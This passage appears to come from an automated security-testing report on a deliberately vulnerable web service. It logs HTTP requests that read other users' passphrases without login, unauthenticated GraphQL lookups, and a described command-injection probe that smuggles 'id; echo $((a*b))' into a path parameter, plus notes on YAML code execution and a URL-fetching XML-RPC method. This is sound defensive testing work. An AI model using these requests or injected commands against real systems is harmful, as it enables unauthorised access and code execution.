The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An attacker with no login, or any other account, can fetch another user's saved passphrase and reminder simply by knowing their username, via GET /api/v2/passphrase/<username>.
```

**Normal request · step 3** · `POST /api/v2/passphrase` as account-1 → 200, 29 bytes

```text
Test agent: account-1 stores a passphrase/reminder containing the test marker
```

```http
POST /api/v2/passphrase HTTP/1.1

{"passphrase":"vrfcd5812ca7d7cf580","reminder":"vrfcd5812ca7d7cf580"}

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Passphrase Saved Successfully
```

**Normal request · step 7** · `GET /api/v2/passphrase/suite-alice` as account-1 → 200, 71 bytes

```text
Test agent: account-1 reads its own passphrase record back
```

```http
GET /api/v2/passphrase/suite-alice HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

[{"passphrase":"vrfcd5812ca7d7cf580","reminder":"vrfcd5812ca7d7cf580"}]
```

**Attack · step 8** · `GET /api/v2/passphrase/suite-alice` as anonymous → 200, 71 bytes

```text
Test agent: Unauthenticated request for the same username returns the identical record
⟦vrfcd5812ca7d7cf580⟧: owner's secret passphrase leaked with no credentials
```

```http
GET /api/v2/passphrase/suite-alice HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

[{"passphrase":"⟦vrfcd5812ca7d7cf580⟧","reminder":"⟦vrfcd5812ca7d7cf580⟧"}]
```

**Attack · step 9** · `GET /api/v2/passphrase/suite-alice` as account-2 → 200, 71 bytes

```text
Test agent: A different logged-in account requests the same username and also receives the identical record
```

```http
GET /api/v2/passphrase/suite-alice HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json

[{"passphrase":"vrfcd5812ca7d7cf580","reminder":"vrfcd5812ca7d7cf580"}]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/v2/passphrase/:username` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: the marker is visible without a login, so the resource is public unless the application itself keeps it to its owner: plan existing with records and list_path to show that (VER-087….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/v2/passphrase/:username

the agent said: "An unauthenticated request can read another user's passphrase/reminder by username, which should require the owner's own login."
verdict not accepted: the marker is visible without a login, so the resource is public unless the application itself keeps it to its owner: plan existing with records and list_path to show that (VER-087)
verdict not accepted: the marker is visible without a login, so the resource is public unless the application itself keeps it to its owner: plan existing with records and list_path to show that (VER-087)
```

</details>

Cross-run key `src/routes/passphrase.js|CWE-639` · files: `evidence/T-038-b0ef1dcfdd62e8e0-poc.har`, `evidence/T-038-b0ef1dcfdd62e8e0-unauthenticated-passphrase-lookup-by-username-http-1.png`, `evidence/T-038-b0ef1dcfdd62e8e0-unauthenticated-passphrase-lookup-by-username-http-2.png` · [test details](#details-t-038)

<a id="t-028"></a>
#### 🟦 T-028 · GraphQL user lookup has no authentication or owner check — schema.js:78

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | clear | 2027-01-01 17:10 CET | [F-028](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-028) |

Runtime test: no result. No proof: the test ran, but the request as account-1 was not answered with content.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /graphql` | account-1 | 200, 2235 bytes |
| **6** | `POST /graphql` | anonymous | 200, 2235 bytes |
| **7** | `POST /vrf0a1d6c5521c1aca2` | anonymous | 404, 159 bytes |
| **10** | `POST /graphql` | account-1 | 200, 2235 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-028-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 5** (signed-in account) · `POST /graphql` as account-1 → 200, 2235 bytes

```http
POST /graphql HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"query":"# vrf0a1d6c55\nquery($id: ID){ userFindbyId(id: $id) { id username admin } }","variables":{"id":"1"}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

[body not kept: compared in code only (VER-057), 2235 bytes]
```

**Normal request · step 10** (signed-in account) · `POST /graphql` as account-1 → 200, 2235 bytes

```http
POST /graphql HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"query":"# vrf0a1d6c55\nquery($id: ID){ userFindbyId(id: $id) { id username admin } }","variables":{"id":"2"}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/errors/0/message: "Query was already executed: User.findOne({ _id: '2' })"
/errors/0/locations/0/line: 2
/errors/0/locations/0/column: 17
/errors/0/path/0: "userFindbyId"
/errors/0/extensions/code: "INTERNAL_SERVER_ERROR"
/errors/0/extensions/exception/originalStack: "Error\n    at model.Query.exec (/home/dvws-node/node_modules/mongoose/lib/query.js:4437:28)\n    at Query.then (/home/dvws-node/node_modules/mongoose/lib/query.js:4577:15)\n    at
[…] excerpt; full record in HAR
/errors/0/extensions/exception/stacktrace/0: "MongooseError: Query was already executed: User.findOne({ _id: '2' })"
```

**Attack · step 6** (without login) · `POST /graphql` as anonymous → 200, 2235 bytes

```text
Compared with the normal request in step 5: same status 200, the identical answer, compared in code over the whole body, which is not kept.
```

```http
POST /graphql HTTP/1.1
content-type: application/json

{"query":"# vrf0a1d6c55\nquery($id: ID){ userFindbyId(id: $id) { id username admin } }","variables":{"id":"1"}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/errors/0/message: "Query was already executed: User.findOne({ _id: '1' })"
/errors/0/locations/0/line: 2
/errors/0/locations/0/column: 17
/errors/0/path/0: "userFindbyId"
/errors/0/extensions/code: "INTERNAL_SERVER_ERROR"
/errors/0/extensions/exception/originalStack: "Error\n    at model.Query.exec (/home/dvws-node/node_modules/mongoose/lib/query.js:4437:28)\n    at Query.then (/home/dvws-node/node_modules/mongoose/lib/query.js:4577:15)\n    at
[…] excerpt; full record in HAR
/errors/0/extensions/exception/stacktrace/0: "MongooseError: Query was already executed: User.findOne({ _id: '1' })"
```

**Control · step 7** (random path next to it, without login) · `POST /vrf0a1d6c5521c1aca2` as anonymous → 404, 159 bytes

```http
POST /vrf0a1d6c5521c1aca2 HTTP/1.1
content-type: application/json

{"query":"# vrf0a1d6c55\nquery($id: ID){ userFindbyId(id: $id) { id username admin } }","variables":{"id":"1"}}

HTTP/1.1 404 Not Found
content-type: text/html; charset=utf-8

[body not kept: compared in code only (VER-057), 159 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/graphql` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — the request as account-1 was not answered with content.
- **Runtime test** — no result. No proof: the test ran, but the request as account-1 was not answered with content.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /graphql
Responses  crafted 200, 2235 B · 404, 159 B

the agent said: "The userFindbyId GraphQL resolver performs no caller or role check, so a request without credentials should get the same answer as a normal authenticated account for an id lookup."

experiment check: the request as account-1 was not answered with content
```

</details>

Cross-run key `src/graphql/schema.js|CWE-862` · files: `evidence/T-028-poc.har`, `evidence/T-028-graphql-user-lookup-has-no-authentication-or-owner-check-http-1.png` · [test details](#details-t-028)

<a id="t-037"></a>
#### 🟦 T-037 · GraphQL note lookup ignores the note owner — schema.js:86

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2027-01-01 17:12 CET | [F-037](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-037) |

Runtime test: no result. Agent's assessment: Source confirms noteFindbyId resolver (schema.js:85-87) calls Note.findById(args.id) with no ownership/auth check, matching the finding.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Source confirms noteFindbyId resolver (schema.js:85-87) calls Note.findById(args.id) with no ownership/auth check, matching the finding.

Cross-run key `src/graphql/schema.js|CWE-639` · [test details](#details-t-037)

<a id="t-060"></a>
#### 🟦 T-060 · SOAP user directory has no authentication or role check — user-service.js:54

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2027-01-01 17:06 CET | [F-060](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-060) |

Runtime test: no result. Agent's assessment: The route requires a raw text/xml request body parsed by bodyParser.text middleware, but the available http_request tool only sends JSON or form-encoded bodies, which an earlier body parser (json/urlencoded) apparently consumes first, leav….

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `POST /dvwsuserservice` | anonymous | 500, 39 bytes |
| 7 | `POST /dvwsuserservice` | anonymous | 500, 39 bytes |
| 9 | `POST /dvwsuserservice` | anonymous | 500, 39 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The route requires a raw text/xml request body parsed by bodyParser.text middleware, but the available http_request tool only sends JSON or form-encoded bodies, which an earlier body parser (json/urlencoded) apparently ….

Cross-run key `src/services/soap/user-service.js|CWE-862` · files: `evidence/T-060-poc.har`, `evidence/T-060-soap-user-directory-has-no-authentication-or-role-check-http-1.png` · [test details](#details-t-060)

### Path traversal

<a id="t-016"></a>
#### 🟦 T-016 · Path traversal — files.js:81

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-22 · path traversal | not-reviewed | 2027-01-01 17:14 CET | [F-016](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-016) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /api/upload` | account-1 | 400, 34 bytes |
| 4 | `POST /api/upload` | account-1 | 400, 34 bytes |
| 5 | `POST /api/upload` | account-1 | 400, 34 bytes |
| 6 | `POST /api/upload` | account-1 | 400, 34 bytes |
| 7 | `POST /api/upload` | account-1 | 200, 98 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 5 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

Cross-run key `src/controllers/files.js|CWE-22` · files: `evidence/T-016-poc.har`, `evidence/T-016-path-traversal-http-1.png` · [test details](#details-t-016)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-004"></a>
<details>
<summary>T-004 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/v2/sysinfo/:command
  hypothesis: The :command path segment of GET /api/v2/sysinfo/:command is concatenated into a shell command via
    exec without sanitization, allowing arbitrary arithmetic evaluation.
```

**Test agent's explanation** (not proof)

```text
The GET /api/v2/sysinfo/:command endpoint passes the path parameter directly to exec. Injecting a shell command separator followed by arithmetic expressions (id; echo $((a*b)) vs id; echo $((a+b))) produced response length 65 for the multiplication (true) variants and 62 for the addition (false) variants, repeated twice consistently, distinct from baseline 'id' alone (52). This shows the server executed the injected arithmetic shell expression rather than treating the input as a literal command name, confirming arbitrary OS command injection via the :command path segment.
```

**Other observations** (not verified)

```text
No role/authorization check beyond token validity is enforced on this route, matching the finding's description.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-004 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-004: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-007"></a>
<details>
<summary>T-007 · location src/controllers/integrations.js:108 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/v2/integrations/supplier-orders/import
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 21
  path: /api/v2/integrations/supplier-orders/import
  hypothesis: The !js/function YAML tag's source is executed as real JavaScript code (new Function) with access
    to require/process; referencing a known global name succeeds while an unknown name causes a ReferenceError,
    which the handler's catch turns into a 400 response with a different error detail than a successful 201 import,
    proving code evaluation of the tag body (CWE-94) without destructive effects.
```

**Test agent's explanation** (not proof)

```text
Source confirms the sink: yaml.load with a !js/function schema builds new Function from attacker-controlled YAML text and the handler invokes it unconditionally (integrations.js:11, 108). However, every reachable test mechanism failed to actually exercise this sink over HTTP: plain 'form' field submissions never populate req.files.file (multer/busboy expects a real multipart file part), so all attempts returned the generic 400 'Supplier order file is required' regardless of payload content (steps 4-19, 22-29). The raw-body multipart template mechanism required by the tool (body.template with exactly one {{input}}/{{predicate}} placeholder) was refused twice (steps 33-34) since this experiment needs to vary an input embedded deep inside a YAML body while keeping the rest literal, which the available templating constructs do not support for this case. The http_request 'files' parameter uploads a real multipart part but its content is fixed by the Verifier to a generic marker, not the YAML/!js/function payload the exploit requires. No available tool call could deliver attacker-controlled YAML bytes as a proper multipart file to reach the sink, so the code-execution behavior could not be triggered or observed at runtime.
```

**Other observations** (not verified)

```text
Source at src/controllers/integrations.js lines 11 and 108 shows an unsafe !js/function YAML tag constructing new Function from attacker text and invoking it with require/process, with no sandboxing â the control architecture matches CWE-94, but this was not verified at runtime.
All form-field (non-multipart-file) submissions were rejected uniformly with 400 'file required', confirming req.files.file needs a genuine multipart file part that the available plan_test/http_request mechanisms could not populate with custom YAML content.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms the sink: handler unconditionally calls batch.postImport(require, process) when batch.postImport is a function, with no allow-list or sandbox.
QA interpretation from review 1. Step 2 (observed). Source confirms the !js/function tag is registered via a custom YAML schema that builds new Function(source) from attacker-controlled tag text.
QA interpretation from review 1. Step 30 (open). Runtime attempts to trigger the sink via HTTP all returned generic 400 file-required errors because plain form-field submissions never populated req.files.file; the code-execution effect was not actually observed over HTTP.
QA interpretation from review 1. Step 34 (open). Raw multipart body templating needed to place attacker YAML into a true multipart file part was refused by tooling (requires single {{input}} placeholder), leaving no available mechanism to deliver the exploit payload as a real multipart upload.
```

</details>
<details>
<summary>T-007 · location src/controllers/integrations.js:11: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-038 sent POST /api/v2/passphrase, answered 200.

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-007: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-032 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-032: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040 · location src/services/soap/user-service.js:34: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The SOAP /dvwsuserservice handler requires a raw XML-formatted request body, and the XML-RPC /xmlrpc handler requires a raw XML-RPC-serialized body with content-type text/xml or application/xml. The available http_request tool only supports sending JSON-object or form-urlencoded bodies; both attempts (steps 4 and 6) resulted in the literal JSON/form-encoded text being passed through as the body, which the SOAP XML parser rejected as malformed XML before ever reaching the username-lookup or auth-free logic at user-service.js:34. The identical 500 parse errors for unauthenticated and account-1 requests (steps 4 and 5) only show that malformed input fails identically pre-parse, not that authenticated vs unauthenticated business logic behaves identically, since neither request ever reached the vulnerable code path (the getElementsByTagName/User.findOne logic). No raw-body capability exists to construct a well-formed SOAP envelope or XML-RPC methodCall payload, so the XML-RPC route (dvws.CheckUptime) was never reachable either. This is a tool/capability gap, not a negative access-control finding: the missing-authentication code path at user-service.js:34 was never actually exercised with a well-formed request.
```

**Other observations** (not verified)

```text
Source confirms POST /dvwsuserservice has no auth/role check before calling User.findOne (user-service.js:34), and POST /xmlrpc's dvws.CheckUptime similarly has no auth check before calling needle.get on attacker-supplied URL (server.js:38), consistent with the finding description.
Testing was blocked by inability to send a raw XML body (SOAP envelope or XML-RPC methodCall) with the correct content-type via the available http_request tool; only JSON-object and form-urlencoded bodies could be sent, both of which fail XML parsing before reaching the vulnerable authorization-free code.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). Unauthenticated POST to /dvwsuserservice with a malformed XML body produced a 500 ParseError.
QA interpretation from review 1. Step 5 (observed). Same malformed body with account-1 role produced a byte-identical 500 ParseError, suggesting no auth check differentiates the two, though both are parse failures rather than successful invocations.
QA interpretation from review 1. Step 6 (open). Form-encoded body reached a different error (xml.search is not a function) but was not repeated with an authenticated identity to confirm the same no-differentiation pattern.
QA interpretation from review 1. Step 1 (open). Source review confirms no auth check in the /dvwsuserservice handler body, but the /xmlrpc CheckUptime route from the same finding was never exercised by any step.
QA interpretation from review 2. Step 4 (observed). Unauthenticated POST to /dvwsuserservice with a JSON body produced a 500 parse error before reaching the username-lookup/auth-free logic, showing the body was not serialized as raw XML.
QA interpretation from review 2. Step 5 (observed). Identical account-1 request produced a byte-identical 500 parse error, consistent with no auth differentiation but only at the pre-parse stage, not the vulnerable code path.
QA interpretation from review 2. Step 8 (open). XML-RPC server source for dvws.CheckUptime was read but no http_request was ever sent to /xmlrpc, leaving that half of the finding completely untested despite an available callback listener capability.

Despite prior feedback flagging that /xmlrpc (dvws.CheckUptime) was never exercised, the only new action after that feedback was reading the xml-rpc server source (step 8); no http_request was ever sent to /xmlrpc. The finding explicitly asserts an unauthenticated exploit path via POST /xmlrpc dvws.CheckUptime with a callback URL, and a callback listener capability is available, but this half of the finding remains completely untested. The proposed verdict should reflect that the XML-RPC route claim is untested, not just that the SOAP route had a body-encoding limitation.
Follow-up question: Can a raw text/xml body implementing a valid XML-RPC methodCall for dvws.CheckUptime (with the callback listener URL as the param) be POSTed to /xmlrpc both unauthenticated and as account-1, to check whether the callback fires and whether behavior differs by identity?

For the SOAP route, the http_request tool only supports json/form bodies which get serialized incorrectly (JSON stringified or form-encoded) rather than sent as raw text/xml, so the parser never got a well-formed envelope. This is a genuine tool-capability gap for that route, but it was never confirmed whether the tool has any raw-text body option that was simply unused.
Follow-up question: Does the http_request tool support a raw-body or text/xml content-type parameter distinct from json/form that was not attempted in steps 2-6, which could deliver a well-formed SOAP envelope to reach user-service.js:34?
```

</details>
<details>
<summary>T-040 · location src/services/xml-rpc/server.js:38 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-038 sent POST /api/v2/passphrase, answered 200.

**Test agent's explanation** (not proof)

```text
indicative, not proven: Source confirms the /xmlrpc handler (server.js:38) has no authentication/authorization check in its code path before dispatching to methods like dvws.CheckUptime. Runtime testing (steps 6-7) showed identical behavior for anonymous and account-1 requests, but both requests used a malformed (JSON, not XML-RPC) body and only reached the XML parser, failing with a -32700 parse fault before method dispatch. This demonstrates no auth check occurs prior to parsing, but does not demonstrate the vulnerable method dvws.CheckUptime actually executes for an unauthenticated caller identically to an authenticated one. The access-control plan_test tooling required an operator-supplied test resource for this proof path which was not available/accepted (steps 2,9), and no valid XML-RPC envelope could be sent within the remaining budget to complete cross-identity contrast at the method-execution level. Proof is therefore incomplete. Earlier proof attempt was not accepted: declare an access-control plan using an operator-supplied test resource
```

**Other observations** (not verified)

```text
Source at src/services/xml-rpc/server.js router.post('/') has no auth middleware or check before deserializing and dispatching to handler methods including dvws.CheckUptime, which performs an outbound needle.get to a caller-supplied URL (SSRF-like callback).
Anonymous and account-1 requests with the same malformed body produced byte-identical -32700 parse-fault responses (steps 6,7), consistent with no auth check but not proof of method-level execution without auth since dispatch was never reached.
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 6 (open). Anonymous POST with malformed (non-XML) body to /xmlrpc returns a -32700 parse-error fault before reaching method dispatch; does not exercise dvws.CheckUptime.
QA interpretation from review 1. Step 7 (open). Same malformed body sent with account-1 role produces byte-identical parse-error response; confirms parser itself is unauthenticated but not that the targeted method handler runs without auth.

Steps 6-7 sent a JSON object ({"marker":...}) as body, not valid XML-RPC content. The parser failed with a -32700 parse fault before reaching method dispatch or dvws.CheckUptime. Identical parse-error responses for anon vs account-1 only show the parser fails the same way regardless of auth header -- it never shows the actual vulnerable method (dvws.CheckUptime) executes without authentication, which is the stated hypothesis.
Follow-up question: Can you resend a well-formed XML-RPC methodCall envelope invoking dvws.CheckUptime with a marker param, both anonymously and as account-1, so the response reflects actual method execution rather than a parse fault?

The proposed verdict claims the test shows 'the handler executes the same code path regardless of credentials' based on two parse-error responses that never reached method dispatch. This is broader than what was observed: only that no auth check occurs before XML deserialization.
Follow-up question: Will the verdict be narrowed to 'no auth check occurs prior to XML-RPC parsing' unless a valid payload reaching the method dispatcher is demonstrated?
```

</details>
<details>
<summary>T-040: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-038"></a>
<details>
<summary>T-038: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/v2/passphrase/:username
  hypothesis: An unauthenticated request can read another user's passphrase/reminder by username, which should require
    the owner's own login.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the marker is visible without a login, so the resource is public unless the application itself keeps it to its owner: plan existing with records and list_path to show that (VER-087). Agent's claim: account-1 stored a passphrase/reminder marked with vrfcd5812ca7d7cf580 via POST /api/v2/passphrase (step 3), then read it back at GET /api/v2/passphrase/suite-alice (step 7) receiving the marker. The identical request sent without any role (step 8) and as a different normal account (step 9) both returned the exact same marker-bearing record, byte-identical to the owner's read. This shows the route performs no ownership/authentication check at all: any unauthenticated client or any other account can read another user's stored passphrase by username, confirming CWE-639 unauthenticated passphrase lookup by username.
```

**Other observations** (not verified)

```text
Route GET /api/v2/passphrase/:username has no validateToken middleware and performs no ownership check, confirming the source-level finding at passphrase.js:17.
Prerequisite read: GET /api/v2/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/v2/users/profile, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 7 (observed). Account-1, authenticated, reads back its own just-created passphrase record and receives the marker, confirming the write succeeded and establishing the baseline owner-authenticated response.
QA interpretation from review 1. Step 8 (observed). An identical GET request sent with no role/token returns the exact same byte-identical marker-bearing record, demonstrating the route requires no authentication to read another user's passphrase.
QA interpretation from review 1. Step 9 (observed). Account-2 (a different unprivileged account) issues the same GET and receives the identical record, demonstrating no ownership check restricts the read to the creating account.
QA interpretation from review 1. Step 10 (open). The contract's 'existing' access_proof leg (reading a record the test did not itself create) was not satisfied; the system flagged the proof as insufficient and no remaining steps were available to address it.

The proof_contract lists access_proofs as both 'owner' and 'existing', implying two distinct record scenarios are expected: one created by the test (owner) and one pre-existing record not created by the requester (existing/list_path). Steps 3-9 only exercise the owner-created record (account-1 creates, then reads it back unauthenticated and as account-2). There is no second read targeting a record the test did not itself create, so the 'existing' leg of the access_proofs requirement remains unaddressed, which is consistent with the system's own 'insufficient' feedback at steps 10-11.
Follow-up question: With any remaining steps, can the test request a passphrase record for a username that was not created by the test's own accounts (e.g., a pre-seeded or admin-owned account), to show the unauthenticated read also exposes records the requester never wrote, ruling out a narrower 'only self-authored test data is exposed' interpretation?

The byte-identical marker returned across the owner's authenticated read, the fully unauthenticated read, and account-2's read is strong evidence the route performs no ownership/authentication check. However, since remaining_test_steps is 0, no further corrective step can be run in this variant to satisfy the outstanding 'existing record' requirement the contract demands.
Follow-up question: Given zero remaining steps, should the verdict for this variant be limited to what was actually observed (unauthenticated and cross-account disclosure of a test-created record) rather than generalized to all passphrase records including ones neither test account created?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-028"></a>
<details>
<summary>T-028: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-038 sent POST /api/v2/passphrase, answered 200.

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /graphql
  hypothesis: The userFindbyId GraphQL resolver performs no caller or role check, so a request without credentials
    should get the same answer as a normal authenticated account for an id lookup.
```

**Test agent's explanation** (not proof)

```text
The userFindbyId resolver as evidenced in schema.js:78 calls User.findById with no caller/role check, matching the finding's claim. However, every live test against /graphql (with account-1 credentials, without any credentials, and with a different id) returned an identical internal server error ('Query was already executed: User.findOne(...)') rather than actual user record data (username/admin/hash). This is a server-side bug (apparent Mongoose query-object reuse) that prevented any data from ever being returned, to either an authenticated or unauthenticated caller. The access-control comparison step itself reported 'proof missing' because the account-1 request was never answered with content. While the unauthenticated and authenticated requests behaved identically (both errored the same way), this only shows the bug affects all callers equally, not that sensitive data was disclosed without authorization. No response in any test actually exposed a user record, so the finding's specific claim (the resolver returns user data including a password hash to an unauthenticated caller) could not be confirmed or refuted with concrete evidence.
```

**Other observations** (not verified)

```text
Experiment without proof: the request as account-1 was not answered with content
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 2. Step 2 (observed). Source confirms userFindbyId resolver calls User.findById(args.id) with no caller/role check, matching the finding's code-level claim.
QA interpretation from review 2. Step 6 (observed). Unauthenticated POST /graphql for id=1 returned a 500 Mongoose 'Query was already executed' error, not user data.
QA interpretation from review 2. Step 5 (observed). Authenticated (account-1) request for the same id=1 query also returned no usable content (body withheld/errored), so the access-control comparison could not establish a difference.
QA interpretation from review 2. Step 10 (open). Authenticated request with a different id=2 still errored identically; the repeated identical Mongoose error across roles and ids leaves open whether any caller, authorized or not, can ever actually retrieve a user record through this resolver in the running configuration.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-037"></a>
<details>
